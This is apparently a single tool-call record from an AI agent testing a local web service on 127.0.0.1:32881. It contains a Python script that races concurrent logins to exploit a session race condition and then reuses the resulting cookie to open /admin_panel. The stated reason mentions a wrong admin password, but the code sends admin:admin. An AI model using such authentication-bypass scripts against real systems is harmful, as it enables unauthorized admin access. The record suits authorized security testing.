# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"TOCTOU 双登录竞态: 并发 test:test 与 admin:wrongpw, 检查新会话角色","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, threading, time, re\nHOST, PORT = \"127.0.0.1\", 32881\n\ndef recv_all(s, wait=0.5):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\nhits = []\nlock = threading.Lock()\nbarrier = threading.Barrier(10)\n\ndef do_login(u, p, tag):\n    barrier.wait()\n    body = f\"username={u}\u0026password={p}\"\n    pkt = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\"\n    s = socket.create_connection((HOST, PORT), timeout=10)\n    s.sendall(pkt.encode())\n    d = recv_all(s)\n    s.close()\n    with lock: hits.append((tag, d))\n\nfor i in range(1, 6):\n    hits.clear()\n    kinds = [(\"test\",\"test\",\"T\")]*5 + [(\"admin\",\"admin\",\"A\")]*5\n    ts = [threading.Thread(target=do_login, args=k) for k in kinds]\n    for t in ts: t.start()\n    for t in ts: t.join()\n    ok_A = [d for tag,d in hits if tag==\"A\" and b\"302\" in d.split(b\"\\r\\n\")[0]]\n    print(f\"round {i}: admin 302 count = {len(ok_A)}\")\n    if ok_A:\n        m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", ok_A[0])\n        ck = m.group(1).decode()\n        c = socket.create_connection((HOST, PORT), timeout=10)\n        c.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={ck}\\r\\n\\r\\n\".encode())\n        r = recv_all(c); c.close()\n        print(\"admin_panel with admin-302 cookie:\", len(r.split(b\"\\r\\n\",1)[-1]), b\"errorModal\" in r)\nprint(\"done\")\nEOF"},"identifier":"dual_login_race"}
```

